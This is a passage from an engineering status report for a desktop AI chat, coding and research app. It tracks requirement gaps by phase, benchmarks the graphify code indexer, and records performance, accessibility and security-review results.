| G-2.2 | Anthropic first-class (streaming, tools, effort/thinking, caching, vision, PDF, model list) | Implemented (task 2.2; see PROGRESS) | Native bounded Messages SSE preserves signed/redacted thinking through a real tool loop, multimodal inputs, cache usage/breakpoints, pagination and count_tokens. Active kind, OS credential references, headless selection and Settings/onboarding discovery are wired; historical archives remain archived. 39 native fixture cases; full gate 1,104 backend/4 existing skips and 477 frontend, browser and actual Electron pass. Live not run without a key; capability persistence/UI gating remain 2.4. | 2.2 |
| G-2.3 | OpenAI-compatible adapter with custom base URL (OpenAI, LM Studio, …) | Implemented (task 2.3; see PROGRESS) | Active optional-key kind reuses the adapter, selects official OpenAI completion limits, validates custom endpoints before credential writes and preserves archived rows. 38 new cases; 1,142 backend/4 existing skips, 478 frontend, full source/browser gate and actual Electron acceptance pass. Live OpenRouter unavailable at US$0/US$5; no live success claimed. | 2.3 |
| G-2.4 | Capability flags per model drive the UI                                                                            | Fixed locally                            | Model-scoped metadata/limits/pricing and reasoning defaults persist through backed-up settings v11. Reported efforts drive UI; mandatory reasoning cannot offer disable; generic/vLLM flags are user-set. Unsupported native inputs fail before HTTP. Direct attachment UI retains task 4.4. Full source/browser gate passes (1,163 backend / 481 frontend).                                                                                                                                                                                                                                        | 2.4  |
| G-2.5 | Retries with backoff + jitter, retry-after, timeouts, clean cancel | Implemented (task 2.5; see PROGRESS) | Shared full jitter with bounded server headers, exact transient statuses and permanent typed-error guards; retries stop after text/thinking. Cancel/backoff and explicit partial-stream closure release HTTP responses. 124 new cases; source/browser gate passes with 1,060 backend/4 existing skips and 473 frontend. Retry-card UI stays B-045/3.7. | 2.5 |
| G-2.6 | One streaming pipeline, rAF batching, partial content kept on failure | Fixed locally | Transcript v10 retains interrupted output and typed error metadata; failed runs stay failed. Completed Markdown is memoized, live highlighting debounced, shell subscriptions use IDs. Final synthetic 20k-token fixture: 39.3 FPS average / p95 33.4 ms; full source/browser/Windows app gates pass. | 2.6 |
| G-2.7 | Tool registry: validation, per-tool permission, approvals, timeouts, truncation + full output, audit of every call | Implemented and verified (2026-10-13 review) | Dispatch runtime, exact-command scoped grants, approval expiry, execution timeout excluding approval waiting, bounded redacted retained output/REST/trace, read limits and decision/duration/actor fields. Acceptance testing is deferred under the owner's all-phase implementation-first strategy. **Verified:** `test_tool_permissions.py` (decision, who decided and duration on every result; approval timeout; remembered approvals scoped to the exact command and reset when permissions change) and the two e2e approval tests in `acceptance.spec.ts`. | 2.7 |
| G-2.8 | Token counting, context meter, automatic visible compaction | Implemented and verified (2026-10-13 review) | Vendored offline o200k, bounded native Anthropic counting, calibrated fallback, schema/reserve budgeting, selectable summary model, earlier-turn/long-tool-turn compaction and visible persisted summaries. Source types/lint/contracts/secrets pass; behavior, provider-specific limits, reload and frozen packaging remain unverified. **Verified:** `test_context_compaction.py`: older turns summarized without splitting a tool round, older tool outputs shortened inside one long turn, the model-written summary from the compaction model or a labelled fallback, the summary stored with the conversation; `session.test.ts` and `Conversation.test.tsx` show it again after a reload. | 2.8 |
| G-2.9 | Usage and cost (needed by Phases 4 and 7) | Implemented and verified (2026-10-13 review) | Only the last model call's usage is stored (B-023); no price data anywhere. **Verified:** `test_usage_ledger.py`: per-call cost with cache and long-prompt rates, a multi-round tool run summed per run and per conversation, estimates flagged, unknown costs left unknown. The review corrected the Anthropic table (B-060). | 2.9 |

### 6.3 App shell, design system, UI sweep (spec Phase 3)

| ID | Requirement | Status | Evidence and gap | Task |
| ----- | -------------------------------------------------------------------- | ------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ---- |
| G-3.1 | Chat/Code/Research switcher + home visible everywhere | Implemented (task 3.1; see PROGRESS) | Sidebar-only switcher (`SessionSidebar.tsx`). | 3.1 |
| G-3.2 | Mode switch preserves conversation, scroll, running tasks | Implemented (task 3.1; see PROGRESS) | `Workbench.tsx` `onSelectMode` → `startConversation()` resets the single session store. Runs keep going server-side. | 3.1 |
| G-3.3 | Settings save immediately and persist | Implemented (task 3.2; see PROGRESS) | Most sections need "Save changes"; per-workspace overrides save instantly. | 3.2 |
| G-3.4 | Ctrl+K palette everywhere; Ctrl+/ shortcut reference | Implemented (task 3.3; see PROGRESS) | Palette only inside the workbench, no home or mode commands; no shortcut reference. | 3.3 |
| G-3.5 | Design tokens for everything; no ad-hoc values | Implemented (task 3.4; see PROGRESS) | Tokens exist (`styles/tokens.css`, `themes.css`); 763 raw `px` values, 10 ad-hoc hex colours, 19 distinct `z-index` literals in component CSS. | 3.4 |
| G-3.6 | Light/dark/system, no flash | Present | Hashed inline pre-paint script; compact toggle cannot return to System (B-027). | 3.7 |
| G-3.7 | Shared primitives used consistently | Implemented (task 3.5; see PROGRESS) | Confirm dialog, tooltip, toasts, tab keyboard helper exist; no Button/IconButton, Menu, Skeleton or Tabs component; no toast API with actions. | 3.5 |
| G-3.8 | Explicit idle/loading/streaming/success/empty/error/cancelled states | Implemented (task 3.6; see PROGRESS) | Present on conversation surfaces; inconsistent on lists and panels (see section 4). | 3.6 |
| G-3.9 | UI sweep checklist | Implemented (task 3.7; see PROGRESS) | Auto-scroll with "jump to latest", composer autosize, Enter/Shift+Enter, IME guard, double-submit guard and per-conversation drafts are present; no paste or drop of files; no shared timestamp formatting; console problems listed in section 4. **Verified (2026-10-13):** `console-clean.spec.ts` walks every mode, an approved edit, a research run, every settings section, the palette and the shortcut reference with zero console errors or warnings, against the production build and a development build (`npm --prefix e2e run test:dev`); the screenshot matrix fails on content past the window edge. | 3.7 |

### 6.4 Chat mode (spec Phase 4)

| ID | Requirement | Status | Evidence and gap | Task |
| ------ | ----------------------------------------------------------------------------- | ------- | ------------------------------------------------------------------------------------------------------------------------------------- | ---- |
| G-4.1 | Stop, regenerate, copy; edit any message to branch; ‹ n/m › navigation | Implemented (task 4.1; see PROGRESS) | Stop and copy only; the WebSocket protocol has no regenerate/edit/branch messages and `messages` has no parent. | 4.1 |
| G-4.2 | GFM, highlighted code with label/copy/wrap, KaTeX, Mermaid, tables, sanitized | Implemented (task 4.2; see PROGRESS) | `MarkdownMessage.tsx`: GFM, tables, Shiki, copy, sanitization; no wrap toggle, KaTeX or Mermaid; language-less fences broken (B-011). | 4.2 |
| G-4.3 | Collapsible thinking | Present | `ThinkingCard.tsx`. | 4.3 |
| G-4.4 | Images, PDFs, text/code via picker, drag-drop, paste; previews; clear errors | Implemented (task 4.4; see PROGRESS) | Picker only, text only, pasted into the prompt; binary files offered to the library. | 4.4 |
| G-4.5 | Grouped list, auto titles, rename, pin, delete with undo, FTS5 search | Implemented (task 4.5; see PROGRESS) | Date groups, rename, first-line titles; no pin, no undo (hard cascade delete), client-side title-only search. | 4.5 |
| G-4.6 | Per-conversation model, effort, system prompt; presets; custom instructions | Implemented (task 4.6; see PROGRESS) | Provider fixed at creation; system prompts hard-coded per mode. | 4.6 |
| G-4.7 | Tokens and estimated cost per message and conversation | Implemented (task 4.7; see PROGRESS) | The session reducer discards the `usage` event. | 4.7 |
| G-4.8 | Export Markdown/JSON, import JSON | Implemented (task 4.8; see PROGRESS) | Only research reports and the audit log export. | 4.8 |
| G-4.9 | Ctrl+N, Esc stop, Up edits last, Ctrl+Shift+C copies last | Implemented (task 4.9; see PROGRESS) | Ctrl+N only, and broken while typing (B-012). | 4.9 |
| G-4.10 | (Should) web search + fetch in chat with citations | Implemented (task 4.10; see PROGRESS) | — | 4.10 |
| G-4.11 | (Should) canvas side panel with copy, download, versions | Implemented (task 4.11; see PROGRESS) | — | 4.11 |
| G-4.12 | (Should) projects with shared instructions and files | Implemented (task 4.12; see PROGRESS) | — | 4.12 |

### 6.5 Code mode (spec Phase 5)

| ID | Requirement | Status | Evidence and gap | Task |
| ------ | -------------------------------------------------------------------------------------------------------------------- | ------- | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ---- |
| G-5.1 | Native picker, recent workspaces, workspace in header | Implemented (task 5.1; see PROGRESS) | No recent list. | 5.1 |
| G-5.2 | Confinement: realpath, `..`, symlinks, refuse outside root | Implemented (task 5.2; see PROGRESS) | `sandbox/jail.py` `resolve_in_jail` covers realpath and `..`; symlink logic untested on Windows (4 skipped tests); small resolve-then-write window. | 5.2 |
| G-5.3 | Respect `.gitignore`; skip binary and huge files | Implemented (task 5.2; see PROGRESS) | `.gitignore` only when ripgrep is on PATH (not bundled); size caps but no binary detection. | 5.2 |
| G-5.4 | Read AGENTS.md / CLAUDE.md | Implemented (task 5.3; see PROGRESS) | Root only, and README is injected too, up to 128k characters against a 32k-token default context (`prompts/coding.py`). | 5.3 |
| G-5.5 | Iterative loop with visible todo, verify, iterate to budget | Implemented (task 5.5; see PROGRESS) | Turn limit and plan tool present; no automatic verification after edits; no cost budget; no compaction within a turn. | 5.5 |
| G-5.6 | Tools: list_dir, glob, grep, read_file ranges, edit_file, write_file, run_command (PTY), git, graph_query, todo, web | Implemented (task 5.4; see PROGRESS) | Present: list_dir, read_file (ranges), write_file, edit_file (uniqueness enforced), search_code, run_command (pipes, no PTY), run_tests, plan, code_graph. Missing: glob, git, web tools, PTY. The checklist tool is advertised as `plan`; `todo` dispatches to it and its saved permissions apply (a renamed tool would change prompts, recorded fixtures and the permission table for no behavioural gain). | 5.4 |
| G-5.7 | Plan / Ask / Auto-edit / Full auto + allowlist + denylist; remembered approvals | Implemented (task 5.6; see PROGRESS) | Strict / supervised / full presets and a built-in denylist; no read-only Plan mode, no Auto-edit, no editable allowlist, no session-remembered approvals, no in-conversation selector. | 5.6 |
| G-5.8 | Diffs unified + side-by-side with per-hunk accept/reject and accept-all | Implemented (task 5.7; see PROGRESS) | `DiffView.tsx` has both views; no per-hunk decisions; approval is whole-edit only. | 5.7 |
| G-5.9 | Checkpoint before each turn; one-click rollback independent of git | Implemented (task 5.8; see PROGRESS) | Per-file "before" copies on each write; turn revert is a client-side loop; command side effects not covered; disabled when history retention is off. | 5.8 |
| G-5.10 | Trace with inputs, output, duration, approval decision | Implemented (task 5.9; see PROGRESS) | `ToolCallCard.tsx`; duration measured in the browser and lost on scroll; no decision shown. | 5.9 |
| G-5.11 | File tree, editor tabs, terminal, conversation, diff panel, graph; persisted layout | Implemented (task 5.10; see PROGRESS) | All but the terminal (none; `RuntimePanel.tsx` is a read-only log). Layout persists. | 5.10 |
| G-5.12 | @-mentions for files and symbols | Present | `Composer.tsx`, `mentions.ts`; plain text, no chips. | 5.11 |
| G-5.13 | Session history per workspace with resume | Implemented (task 5.12; see PROGRESS) | Global history; resume works through reconnect replay only. | 5.12 |
| G-5.14 | (Should) MCP client | Deferred (ADR-005: the MCP client is out of scope for this overhaul) | Deferred by decision (PLAN.md). | — |

### 6.6 Graphify (spec Phase 6)

| ID | Requirement | Status | Evidence and gap | Task |
| ----- | ---------------------------------------------------------------------------------------------------------------------- | ------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ---- |
| G-6.1 | Indexing engine decision | Implemented (task 6.1; see PROGRESS) | See section 7. | 6.1 |
| G-6.2 | Graph model: node kinds, edge kinds, metadata | Implemented (task 6.2; see PROGRESS) | graphify gives file and symbol nodes and contains/calls/imports/inherits/implements/references edges; no node kind, end line, signature, docstring, LOC, churn, language, directory or package nodes, or test edges. | 6.2 |
| G-6.3 | Languages: TS/JS/TSX/JSX, Python, Rust, Go, Java, C/C++ | Present | All parsed (section 7). | — |
| G-6.4 | Incremental: content hashes, watcher, background progress, cache in app data | Implemented (task 6.1; see PROGRESS) | Updates only after agent edits, 30 s debounce, whole-repo rebuild (section 7); writes `graphify-out/` into the repo (B-019); no watcher; progress is a boolean. | 6.1 |
| G-6.5 | WebGL renderer, worker layout, semantic zoom, 3 layouts, colour/size modes, minimap, breadcrumb, legend, fit, keyboard | Implemented (task 6.4; see PROGRESS) | Canvas 2D with an O(n²) force layout in a worker; cluster drill-in, zoom, fit and a keyboard list exist; the rest is missing. | 6.4 |
| G-6.6 | Search, details, open in editor, hover, filters, focus N-hop, path, impact, insights, export | Implemented (task 6.5; see PROGRESS) | Details panel, fixed 2-hop focus, path/impact/hubs as text queries; no search, filters, hover highlighting, visual path or impact, cycles, orphans or export. | 6.5 |
| G-6.7 | Editor ↔ graph, agent `graph_query`, live highlights, architecture overview | Implemented (task 6.6; see PROGRESS) | Agent tool `code_graph` (query/path/explain/affected/god-nodes) without find-symbol, callers/callees or module summary; overview renders graphify's report; no "show in graph" or live highlighting. | 6.6 |

### 6.7 Research mode (spec Phase 7)

| ID | Requirement | Status | Evidence and gap | Task |
| ----- | --------------------------------------------------------------------------------------------------------------------------------- | ------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ---- |
| G-7.1 | Clarify → editable plan → parallel workers → reflect loop → synthesize → verify → deliver | Implemented (Phase 7); live eval: owner | One sequential loop; plan visible but not editable; no clarify, workers or reflect; verification is structural (excerpt must appear verbatim in the fetched page; citation numbers in range) and reports are stamped validated without a claim check (B-026). | 7.2 |
| G-7.2 | Evidence note: claim, excerpt, URL, title, publisher, date | Implemented (Phase 7); live eval: owner | `research_notes`/`research_sources` lack publisher, author, date and locator. | 7.3 |
| G-7.3 | Tavily, Exa, Brave, SearXNG; arXiv, OpenAlex, Semantic Scholar, Wikipedia, URL fetch | Implemented (Phase 7); live eval: owner | Tavily, SearXNG, Perplexica, DuckDuckGo, URL fetch present; Exa, Brave and all four key-free scholarly/encyclopedic sources missing. | 7.4 |
| G-7.4 | User sources indexed locally and searched with the web | Implemented (Phase 7); live eval: owner | The library (`backend/app/rag/`) serves chat only. | 7.4 |
| G-7.5 | Main-content extraction, PDF text, dedupe by URL + hash, page cache, rate limits, polite UA | Implemented (Phase 7); live eval: owner | Stdlib text extraction, isolated pypdf, URL normalisation, 15-minute in-memory cache; no hash dedupe, no rate limiting or robots.txt. | 7.5 |
| G-7.6 | Source quality ranking, dates shown | Implemented (Phase 7); live eval: owner | — | 7.6 |
| G-7.7 | Safety: untrusted content, read-only workers, SSRF guard | Implemented (Phase 7); live eval: owner | SSRF guard is thorough (DNS pinning, redirect re-validation); no prompt-injection tests. | 7.8 |
| G-7.8 | Depth presets, budgets, live cost; live trace with favicons; cancel; steer; hover excerpts; follow-ups; save; MD/PDF/DOCX; resume | Implemented (Phase 7); live eval: owner | Cancel, numbered clickable citations, sources panel, MD/HTML/PDF export present; no presets, time/cost budgets, cost estimate, favicons, steering, hover excerpts, DOCX, or resume after restart; exports drop tables (B-025). | 7.9 |
| G-7.9 | Eval set and scoring script | Implemented (Phase 7); not run: needs a live model (owner) | — | 7.1 |

### 6.8 Hardening (spec Phase 8)

| ID | Requirement | Status | Evidence and gap | Task |
| ----- | -------------------------------------------------------------------------------------- | ------- | ------------------------------------------------------------------------------------------------------- | ---- |
| G-8.1 | Virtualized lists, memoized markdown, lazy heavy modules, measured startup/TTFT/memory | Implemented (Phase 8) | Transcript virtualized (11 rows mounted for 200 messages); session list paged by 100; file-tree children mounted on expand; graph, editor, terminal, KaTeX, Mermaid lazy. Measured: see section 8. TTFT through OpenRouter was not measured: the account has no credit (FINAL_REPORT section 4). | 8.1 |
| G-8.2 | WCAG 2.2 AA, axe on every screen | Implemented (Phase 8) | `e2e/specs/accessibility.spec.ts`: axe (WCAG 2.0/2.1/2.2 A+AA) on 32 screens in light and dark, zero serious or critical; keyboard walkthrough with visible focus and focus return; reduced motion. B-049–B-052 fixed. | 8.2 |
| G-8.3 | Security review, dependency audits clean, no eval | Implemented (Phase 8) | Review in section 8; grep gates in frontend and backend; npm (3 packages) and pip audits clean. | 8.3 |
| G-8.4 | Installer ready for signing, auto-update hook | Implemented and verified (Phase 9: `dist:win`, fuses, checksums, self-check, packaged and portable smokes) | `CSC_LINK`/`CSC_KEY_PASSWORD` signing; electron-updater off unless a feed is configured (https only); ripgrep 15.2.0 bundled and checksum-verified; frozen backend `--self-check`; PyInstaller data for trafilatura, jusText, tld; `THIRD_PARTY_NOTICES.txt` shipped. No certificate available, so builds are unsigned. LICENSE: owner's decision (B-029). | 8.4 |
| G-8.5 | README, docs/ARCHITECTURE.md, CONTRIBUTING, CHANGELOG, .env.example | Implemented (Phase 8) | README (research pipeline, providers, troubleshooting, packaging/signing/updates); `docs/ARCHITECTURE.md` (moved; module and data-flow diagrams, code graph and research rewritten); CONTRIBUTING (hardening suites, security rules, releases); CHANGELOG; `.env.example` kept in sync by test (1.6). | 8.5 |

## 7. Graphify evaluation

The spec asks for an evaluated choice between (a) consuming graphify's output and (b) a native tree-sitter
indexer. graphify was measured on this laptop (22 logical CPUs, Windows 11) on 2026-10-02 with
`graphifyy==0.9.31` installed into a fresh Python 3.14.6 virtualenv. Scripts and raw results are kept in the
session scratchpad; the numbers below are what they printed.

### Fit

| Criterion | Finding |
| --------------------- | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| License | Apache-2.0 (code contributed earlier under MIT; ships `LICENSE`, `LICENSE-MIT`, `NOTICE`). Compatible with bundling; the NOTICE must ship. The project's own license is `LICENSE.txt` (B-029, ADR-055). |
| Windows / Python 3.14 | Installs from wheels in 62 s; tree-sitter grammars available for cp314. |
| Bundling cost | 25 tree-sitter grammar packages plus networkx, numpy, rapidfuzz; not yet in the backend lock or the PyInstaller spec (B-003). |
| Languages | All required ones produce symbol nodes and `contains`/`calls` edges in a 10-language fixture: TS, TSX, JS, JSX, Python, Rust, Go, Java, C, C++ (plus imports where present, `inherits` for Python/Java, `method` for classes). |
| Output location | `GRAPHIFY_OUT=<absolute dir>` (or `extract --out`) keeps the repository untouched: verified, no `graphify-out/` created in either benchmark repo. |
| Graph shape | Undirected node-link JSON. Nodes: `id`, `label`, `file_type`, `source_file`, `source_location` (start line only), `community`. Edges: `relation`, `confidence`, `source_location`, `context`. **No** node kind, end line, signature, docstring, LOC or language. |
| LLM use | `--code-only` and the library path parse locally with no tokens; community naming would call an LLM only if a key is present (the app scrubs keys). |

### Speed and memory

| Repository | Code size | Full `extract --code-only` | `update`, one file changed | `update --no-cluster`, one file changed | `update --no-cluster`, nothing changed |
| ------------------------ | -------------------------------- | -------------------------------------- | -------------------------- | --------------------------------------- | -------------------------------------- |
| pydantic (Python + Rust) | 602 files, 177,869 non-blank LOC | **54.9 s**, peak 1.04 GB (all workers) | 70.1 s | 50.4 s | 98.0 s |
| excalidraw (TS/TSX) | 700 files, 194,345 non-blank LOC | **56.4 s**, peak 0.87 GB | 55.7 s | 50.2 s | 52.7 s |

Library path, pydantic (`graphify.extract.extract`, content-hash cache in app data):

| Stage | Time |
| ------------------------------------------------------------------- | ----------- |
| `collect_files` | 1.6 s |
| Cold `extract()` (parse + resolve) | 113.6 s |
| Warm `extract()`, nothing changed (all files cached) | 132.9 s |
| Warm `extract()`, one file changed | 134.2 s |
| Per-file extractor on `pydantic/fields.py` alone (`extract_python`) | **0.135 s** |

### Conclusion

- **Initial index:** meets the target. Roughly 30 s per 100k LOC, well under a minute.
- **Incremental update:** graphify's own paths miss the "< 1 s for one changed file" target by two orders of
  magnitude. The time is in whole-repo cross-file resolution, not parsing. Every update re-resolves and
  rewrites the entire graph, even when nothing changed.
- **Per-file parsing:** fast (0.135 s for a large file). An incremental index that re-parses only changed files
  with graphify's extractors and re-resolves only the affected edges can meet the target.
- **Recommendation:** a hybrid, recorded as ADR-003 and in PLAN.md (b). Use graphify's parsers for every
  language and for the initial build. Our own index provides incremental updates, enrichment and the graph
  model. Phase 6.0 is a spike that confirms the incremental path before the rest of Phase 6 builds on it.

## 8. Hardening results (Phase 8)

### Performance (8.1)

`e2e/specs/performance.spec.ts` against the production build and the scripted model, Chromium, on the
development laptop (2026-10-10). Numbers are recorded, not tightly asserted; raw output in
`qa-artifacts/performance/metrics.json`.

| Measure | Result |
| ------- | ------ |
| Startup (navigation → interactive landing) | 379 ms (DOMContentLoaded 138 ms) |
| Time to first token (Send → first assistant text, scripted model) | 1.6 s |
| Open a 200-message conversation | 1.6 s |
| Scroll through it end to end | 120 frames, p50 33 ms, p95 34 ms, max 50 ms; 11 rows mounted |
| JS heap after scrolling | 24.8 MB used / 51 MB total |
| Bundle | entry 71.7 KiB; largest lazy chunk 622.6 KiB (budget 500/700) |

### Accessibility (8.2)

`e2e/specs/accessibility.spec.ts`: axe-core 4.13 with the WCAG 2.0/2.1/2.2 A and AA rule sets on the landing
screen, the three mode homes, chat, coding (Plan, Files, Changes, Graph, Trace) and research (Sources, Report)
conversations, all 13 settings sections, the command palette, the research plan review, the approval dialog
and the error state, in light and dark. Every finding is written to `qa-artifacts/accessibility/report.json`.
The first run found 108 serious or critical nodes (B-049–B-052); the final run finds none. The same spec walks
the shell by keyboard (40 tab stops, each visible with a focus indicator; palette and shortcut reference open,
take focus and return it) and checks that the reduced-motion preference leaves no transition or animation.

### Security review (8.3)

| Area | What was checked | Result |
| ---- | ---------------- | ------ |
| CSP and headers | Every response, including errors and 404s | App shell: `default-src 'self'`, hashed inline script, `object-src 'none'`, `frame-ancestors 'none'`; API: `default-src 'none'`; plus nosniff, no-referrer, `X-Frame-Options: DENY`, Permissions-Policy. `style-src 'unsafe-inline'` remains for React style attributes (no script equivalent). |
| Rendering untrusted text | Markdown, KaTeX, Mermaid, citations | rehype-sanitize on every Markdown surface, never rehype-raw; Mermaid in strict mode without HTML labels, shown as an image. Enforced by `frontend/src/test/security-gate.test.ts`. |
| Code evaluation | Renderer, Electron main/preload, backend | No `eval`, `new Function`, string timers, `innerHTML`/`outerHTML`, `insertAdjacentHTML`, `document.write`, `dangerouslySetInnerHTML`; backend has no `eval`/`exec`, pickle/marshal, `shell=True`, `os.system`, unsafe `yaml.load` or `__import__`. Both gates are tests. |
| Confinement | Workspace jail | Junctions, case-insensitive paths, long paths and the resolve/write race covered since 5.2; unchanged. |
| Approvals | Tools and research | Per-tool allow/ask/deny; research workers get a read-only registry (no write, command or send tools), so page text cannot make them act; approving a plan is the run's network consent, and *deny* still wins. |
| Secrets | Storage, logs, diagnostics, egress | OS credential store; redaction on every log handler and on the backend stderr the desktop captures; diagnostics redacted; Tavily/Exa/Brave keys sent only to their official hosts; the owner's email is never sent (OpenAlex has no `mailto`). |
| SSRF | Page, robots and favicon fetches | Redirect, DNS, port, size and time validation on every fetch, including robots.txt and favicons; per-host pacing and an honest user agent. |
| Electron | Window and process | `contextIsolation`, `sandbox`, no `nodeIntegration`; window-open and navigation handlers; permission requests denied; fuses verified on every build (RunAsNode, NODE_OPTIONS and inspector off, asar integrity, app only from asar, cookie encryption). |
| Supply chain | Bundled binaries and data | ripgrep and the o200k tokenizer are accepted only with pinned SHA-256; all npm and Python dependencies exact-pinned. |
| Updates | Auto-update | Off unless a feed is configured; an explicit feed must be https. |
| Dependency audits | `npm audit` (frontend, desktop, e2e); `pip-audit` 2.10.1 on `requirements-dev.lock` | 0 vulnerabilities; no known vulnerabilities. |

Residual: release builds are unsigned until a code-signing certificate is provided (SmartScreen will warn);
GitHub Actions and the Ubuntu build are validated locally only.
